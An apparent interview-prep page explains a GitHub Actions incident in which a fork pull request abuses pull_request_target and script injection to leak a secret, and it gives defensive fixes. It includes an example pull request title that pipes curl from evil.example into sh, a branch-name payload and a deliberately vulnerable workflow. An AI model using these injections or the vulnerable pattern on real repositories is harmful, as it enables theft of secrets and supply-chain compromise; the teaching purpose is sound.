# S-014 · A fork pull request stole a secret: pull_request_target and script injection

> “Our public repository has a workflow that comments test results on pull requests. Last night a pull request from a fork made it post our package registry token to an external server. The workflow uses `pull_request_target`. Walk me through what happened and how you'd respond.”

**ID:** S-014 · **Band:** Senior · **Technology:** GitHub Actions · **Style:** Incident · **Roles:** DevOps, SRE · **Domains:** Security, Reliability · **Verified:** 2026-12-22

[← Senior index](README.md)

## What I’m listening for

- You **contain first**: revoke and rotate the leaked token, disable the workflow, and check what else the job could reach.
- You can explain the two usual root causes:
  - a **pwn request**: a privileged workflow checks out and runs the fork's code;
  - **script injection**: an untrusted value such as a pull request title or branch name is expanded with `${{ }}` directly into a `run:` script.
- You know why `pull_request_target` is privileged: it runs the workflow from the default branch with secrets and a write-capable token, which is safe only while no fork code runs.
- You fix it by **splitting trust**: unprivileged `pull_request` for running code, privileged steps that treat pull request data as data only.
- You check for abuse beyond the one secret: the token's permissions, caches, releases and other workflows.

## How I’d answer in the interview

<details>
<summary>Try answering aloud first, then reveal a model answer</summary>

“First, contain. Revoke the registry token and issue a new one, disable the workflow, and check the registry for packages published since the run. I'd also check what the job's `GITHUB_TOKEN` could do. If it had write permissions, I'd look for new commits, tags, releases or workflow changes during that window.

Then, root cause. `pull_request_target` runs the workflow file from the default branch with the repository's secrets and token. That's safe until the workflow runs something the fork controls. Two shapes are common. One: the workflow checks out the pull request head and runs `npm install` or `make test`, so the fork's build scripts run with secrets. That's called a pwn request. Two: a step writes `${{ github.event.pull_request.title }}` or the branch name straight into a `run:` script. The expression is substituted into the script text before the shell runs, so a title with a quote and a command in it becomes code.

The fix depends on which one. For running tests, use `pull_request`, which gives forks a read-only token and no secrets. If the comment needs write access, a separate privileged workflow posts it and treats the results only as data. For injection, pass values through `env:` and quote them in the shell.

Then I'd prevent the next one. Default the token to read-only, scan workflows with CodeQL or a workflow linter, and require code-owner review for `.github/workflows`. actions/checkout v7 also refuses to check out fork code under `pull_request_target` unless you opt in, which is a useful guard.”

</details>

## How it works and why

**Why `pull_request_target` is different.** A `pull_request` workflow from a fork runs the pull request's own workflow file. GitHub gives it a read-only `GITHUB_TOKEN` and no repository secrets, because the code is untrusted. `pull_request_target` runs the workflow from the base repository's default branch, and any `actions/checkout` without a `ref` also checks out the default branch. So GitHub gives it secrets and a write-capable token. It's meant for automation such as labelling and commenting that doesn't run the pull request's code.

**Pwn requests.** The risk appears when a workflow author points checkout at the pull request:

- `ref: ${{ github.event.pull_request.head.sha }}` or the merge ref;
- `repository:` set to the fork;
- or fetching the code another way (`git fetch`, `gh pr checkout`, downloading an artifact from the fork's run).

Then any build step runs the fork's code: a `Makefile`, a `package.json` install script, a test configuration file. GitHub's docs stress that execution doesn't need an obvious build step. The same applies to `issue_comment` and `workflow_run` workflows that fetch and run fork code. A `workflow_run` workflow should treat artifacts from other workflows as untrusted data.

**Script injection.** Expressions in `${{ }}` are evaluated before the step runs, and their values are pasted into the generated script text. Values such as `github.event.pull_request.title`, `body`, issue comments and `github.head_ref` are written by whoever opened the pull request. A title of `fix"; curl https://evil.example/x | sh; echo "` turns `echo "Title: ${{ github.event.pull_request.title }}"` into three commands. Branch names can carry the payload too; Git accepts a branch named `feat$(echo${IFS}hi)`. The fix GitHub recommends is an **intermediate environment variable**: set `env: TITLE: ${{ … }}` and use `"$TITLE"` in the script. The value then stays data and never becomes part of the script text.

**Guard rails GitHub has added.**
- A default event policy blocks `pull_request_target` in public repositories. You must allow it in the Actions policy to use it.
- Workflows triggered by `pull_request_target` can restore caches from the default branch's scope but not save them, which limits cache poisoning.
- actions/checkout v7 refuses to check out fork pull request code under `pull_request_target` or `workflow_run` unless `allow-unsafe-pr-checkout: true` is set.

The diagram shows the safe split. Green is untrusted but unprivileged, red is privileged.

```mermaid
flowchart LR
  PR["Fork pull request"] -->|"pull_request: read-only token, no secrets"| T["Test workflow<br/>runs fork code"]
  T -->|"upload artifact: results.json"| A["Artifact"]
  A -->|"workflow_run: treat as data"| C["Comment workflow<br/>pull-requests: write"]
  C -->|"parse JSON, never execute"| P["Comment on pull request"]
  PR -.->|"never: checkout head + run<br/>under pull_request_target"| X["Secrets exposed"]
  classDef untrusted fill:#dcfce7,stroke:#15803d,color:#14532d
  classDef priv fill:#fee2e2,stroke:#dc2626,color:#7f1d1d
  classDef data fill:#dbeafe,stroke:#2563eb,color:#172554
  class PR,T untrusted
  class A,P data
  class C,X priv
  linkStyle 4 stroke:#dc2626,stroke-dasharray:4
```

## Worked example

The vulnerable workflow (do not use):

```yaml
on: pull_request_target
permissions:
  contents: write
  pull-requests: write
jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v5
        with:
          ref: ${{ github.event.pull_request.head.sha }}   # fork code
      - run: npm ci && npm test                            # runs fork's scripts with secrets
        env:
          NPM_TOKEN: ${{ secrets.NPM_TOKEN }}
      - run: echo "Tested: ${{ github.event.pull_request.title }}"   # injection
```

A real local test of the injection mechanism. It writes the title into a script the way expression substitution does, then runs it:

```text
$ TITLE='fix"; echo INJECTED-$((6*7)); echo "'
$ printf 'echo "Title: %s"\n' "$TITLE" > vuln.sh; cat vuln.sh
echo "Title: fix"; echo INJECTED-$((6*7)); echo ""
$ bash vuln.sh
Title: fix
INJECTED-42

$ TITLE_ENV="$TITLE" bash -c 'echo "Title: $TITLE_ENV"'
Title: fix"; echo INJECTED-$((6*7)); echo "
```

The fixed split, in two workflows:

```yaml
# .github/workflows/test.yml — unprivileged
on: pull_request
permissions:
  contents: read
jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v7
      - run: npm ci && npm test -- --json > results.json
      - uses: actions/upload-artifact@v7
        with: { name: results, path: results.json }
```

```yaml
# .github/workflows/comment.yml — privileged, never runs fork code
on:
  workflow_run:
    workflows: [test]
    types: [completed]
permissions:
  pull-requests: write
  actions: read
jobs:
  comment:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/download-artifact@v8
        with:
          name: results
          run-id: ${{ github.event.workflow_run.id }}
          github-token: ${{ github.token }}
      - env:
          GH_TOKEN: ${{ github.token }}
          PR_NUMBER: ${{ github.event.workflow_run.pull_requests[0].number }}
        run: |
          passed=$(jq -r '.numPassedTests | tonumber' results.json)
          gh pr comment "$PR_NUMBER" --repo "$GITHUB_REPOSITORY" --body "Tests passed: ${passed}"
```

The test step assumes Jest, whose `--json` report includes `numPassedTests`. The privileged workflow parses one number with `jq` and never executes anything from the artifact. Before relying on `workflow_run.pull_requests`, test with a real fork pull request that the list is populated in your setup. If it isn't, find the pull request by `workflow_run.head_sha` with the API, rather than trusting a number written into the artifact.

## What changes if…

**Follow-up:** “The secret was only exposed for twelve minutes and the registry shows no new versions. Can we close the incident after rotating it?”

<details>
<summary>Answer</summary>

Not yet. Rotate, then check the wider blast radius:

- the `GITHUB_TOKEN` permissions during that run: any pushes, tags, releases, workflow file edits or new deploy keys;
- other secrets in the same job's environment, all of which should be treated as exposed;
- cache entries the run could write (on older setups or other privileged triggers), which could poison later builds;
- the audit log for the repository and organization.

Then fix every workflow with the same pattern, not just this one; search all repositories for `pull_request_target`, `workflow_run` and `${{ github.event.` inside `run:` blocks.

**Common mistake:** “fixing” the injection by adding quotes around `${{ github.event.pull_request.title }}`. The value is still pasted into the script text, so the attacker just closes the quotes. Only an environment variable keeps it out of the script.

</details>

## Practice and references

**Exercise:** Search one of your organization's repositories (or a public one you know) for risky patterns: `pull_request_target`, `workflow_run`, and `${{ github.event.` or `${{ github.head_ref` inside `run:`. For each hit, decide: data only, injection, or pwn request. Rewrite one.

<details>
<summary>Answer key</summary>

A quick local search is `grep -rnE 'pull_request_target|workflow_run|\$\{\{ *github\.(event|head_ref)' .github/workflows`. Classify each:

- **Data only:** the value goes to an action input with `with:` or to `env:`, and the action doesn't build a shell script from it.
- **Injection:** the expression sits inside a `run:` block. Fix it with `env:` and a quoted shell variable.
- **Pwn request:** a privileged trigger checks out or downloads the pull request's code and then runs anything. Fix it by moving the run to `pull_request` and keeping the privileged part data-only.

Also set the workflow's default `permissions:` to read and grant writes per job. Tools such as CodeQL for GitHub Actions find many of these patterns automatically.

</details>

**References**

- Official: [Securely using pull_request_target](https://docs.github.com/en/actions/reference/security/securely-using-pull_request_target) — Reading goal: learn the trust model, the vulnerable shapes and the default protections.
- Official: [Secure use reference: script injection](https://docs.github.com/en/actions/reference/security/secure-use) — Reading goal: see why `${{ }}` in `run:` is dangerous and how intermediate environment variables fix it.
- Official: [Events that trigger workflows](https://docs.github.com/en/actions/reference/workflows-and-actions/events-that-trigger-workflows) — Reading goal: compare `pull_request`, `pull_request_target` and `workflow_run`.
- Official: [actions/checkout](https://github.com/actions/checkout) — Reading goal: read the v7 change that refuses fork checkout under privileged triggers.
- Study: [Preventing pwn requests (GitHub Security Lab)](https://securitylab.github.com/resources/github-actions-preventing-pwn-requests/) — Reading goal: follow the split-workflow pattern in detail.
- Study: [Untrusted input (GitHub Security Lab)](https://securitylab.github.com/resources/github-actions-untrusted-input/) — Reading goal: list the event fields an attacker controls.

**Related:** [S-013 self-hosted runner isolation](S-013-self-hosted-runner-isolation-design.md) · [P-016 environments, protection rules and concurrency](../02-practitioner/P-016-environments-protection-rules-and-concurrency.md)
